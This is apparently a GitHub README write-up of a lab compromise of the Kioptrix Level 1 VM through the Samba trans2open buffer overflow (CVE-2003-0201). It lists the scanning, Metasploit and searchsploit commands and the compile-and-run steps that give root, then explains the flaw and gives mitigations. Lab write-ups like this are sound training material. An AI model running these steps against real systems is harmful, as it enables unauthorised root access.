# 🔐 Kioptrix Level 1 – Samba trans2open Exploit (CVE-2003-0201)

![Platform](https://img.shields.io/badge/Platform-Kali%20Linux-blue)
![Target](https://img.shields.io/badge/Target-Kioptrix%20Level%201-red)
![Vulnerability](https://img.shields.io/badge/CVE-2003--0201-critical)
![Category](https://img.shields.io/badge/Type-Buffer%20Overflow-orange)
![Difficulty](https://img.shields.io/badge/Difficulty-Beginner--Intermediate-yellow)

---

## 📌 Project Overview

This repository documents the complete compromise of the **Kioptrix Level 1** vulnerable virtual machine in a controlled lab environment.

The objective was to obtain **root access** by identifying and exploiting exposed services.

The attack successfully leveraged:

- Network discovery  
- Service enumeration  
- SMB version detection  
- Exploit research  
- Buffer overflow exploitation  
- Remote Code Execution (RCE)  

Final Result: **Root access obtained**

---

## 🎯 Target Information

| Item | Details |
|------|----------|
| Target Machine | Kioptrix Level 1 |
| IP Address | 10.10.0.3 |
| OS | Linux 2.4.x |
| Vulnerable Service | Samba 2.2.1a |
| Exploited CVE | CVE-2003-0201 |
| Access Gained | Root |

---

## 🧭 Attack Methodology

```
Reconnaissance
    ↓
Port Scanning
    ↓
Service Enumeration
    ↓
SMB Version Detection
    ↓
Exploit Research
    ↓
Buffer Overflow Exploitation
    ↓
Root Shell
```

---

# 🔍 Phase 1 – Reconnaissance

Active hosts were identified using ARP scanning:

```bash
netdiscover
```

Target discovered at:

```
10.10.0.3
```

---

# 🔎 Phase 2 – Enumeration

Aggressive Nmap scan:

```bash
nmap -A -sV 10.10.0.3
```

### Open Ports Identified

| Port | Service | Version |
|------|----------|----------|
| 22 | OpenSSH | 2.9p2 |
| 80 | Apache | 1.3.20 |
| 111 | rpcbind | v2 |
| 139 | Samba | smbd |
| 443 | Apache SSL | OpenSSL/0.9.6b |

SMB (Port 139) was selected for further analysis.

---

# 🧪 Phase 3 – Vulnerability Identification

SMB version detection using Metasploit:

```bash
msfconsole
use auxiliary/scanner/smb/smb_version
set RHOST 10.10.0.3
run
```

Result:

```
Samba 2.2.1a
```

Exploit research:

```bash
searchsploit samba 2.2.1a
```

Identified vulnerability:

**Samba trans2open Overflow – CVE-2003-0201**

---

# 💥 Phase 4 – Exploitation

Exploit retrieved:

```bash
searchsploit -m multiple/remote/10.c
```

Compiled:

```bash
gcc 10.c -o exploit
```

Executed:

```bash
./exploit -b 0 10.10.0.3
```

---

# 🏆 Proof of Compromise

```bash
whoami
id
```

Output:

```
uid=0(root)
```

Root access successfully obtained.

---

# 🧠 Vulnerability Summary

- **CVE:** CVE-2003-0201  
- **Type:** Buffer Overflow  
- **Impact:** Remote Code Execution  
- **Affected Versions:** Samba < 2.2.8  

The vulnerability exists in the `call_trans2open()` function.  
Improper bounds checking allows an attacker to overflow a fixed-size stack buffer and overwrite the return address, redirecting execution to malicious shellcode.

Since Samba runs as root, exploitation results in full system compromise.

---

# 🛡 Mitigation & Defensive Recommendations

- Upgrade Samba to version 2.2.8a or later  
- Disable or restrict SMB access externally  
- Apply firewall segmentation  
- Implement patch management  
- Enable ASLR, NX Bit, and DEP protections  

---

# 📂 Repository Structure

```
kioptrix-level1-samba-trans2open/
│
├── README.md
├── LICENSE
├── .gitignore
│
├── lab-setup/
│   ├── <a href="environment.md">environment.md</a>
│   └── <a href="network_details.md">networkdetails.md</a>
│
├── reconnaissance/
│   ├── <a href="netdiscover.txt">netdiscover.txt</a>
│   └── notes.md
│
├── enumeration/
│   ├── nmap_scan.txt
│   ├── smb_version.txt
│   └── service_analysis.md
│
├── exploitation/
│   ├── exploit_reference.md
│   └── execution_reference.txt
│
├── proof/
│   ├── privilege_verification.txt
│   └── root_access.txt
│
├── mitigation/
│   └── defensive_recommendations.md
│
└── screenshots/
    ├── 01_netdiscovery.png
    ├── 02_nmap.png
    ├── 03_msfconsole.png
    ├── 04_smb_enum.png
    └── 05_exploit_root.png
```

---

# 🛠 Tools Used

- Kali Linux  
- Netdiscover  
- Nmap  
- Metasploit Framework  
- Searchsploit  
- GCC  
- VirtualBox  

---

# 🎓 Skills Demonstrated

- Network reconnaissance  
- Service fingerprinting  
- Vulnerability research  
- Exploit compilation  
- Buffer overflow exploitation  
- Root privilege validation  
- Defensive security awareness  

---

# ⚠️ Disclaimer

This project was conducted in a controlled lab environment for educational purposes only.  
No real-world systems were targeted.

---

# 👨‍💻 Author

**Manas Jyoti Boro**  
Cybersecurity Learner | Offensive Security Enthusiast  

---

# 📜 License

MIT License
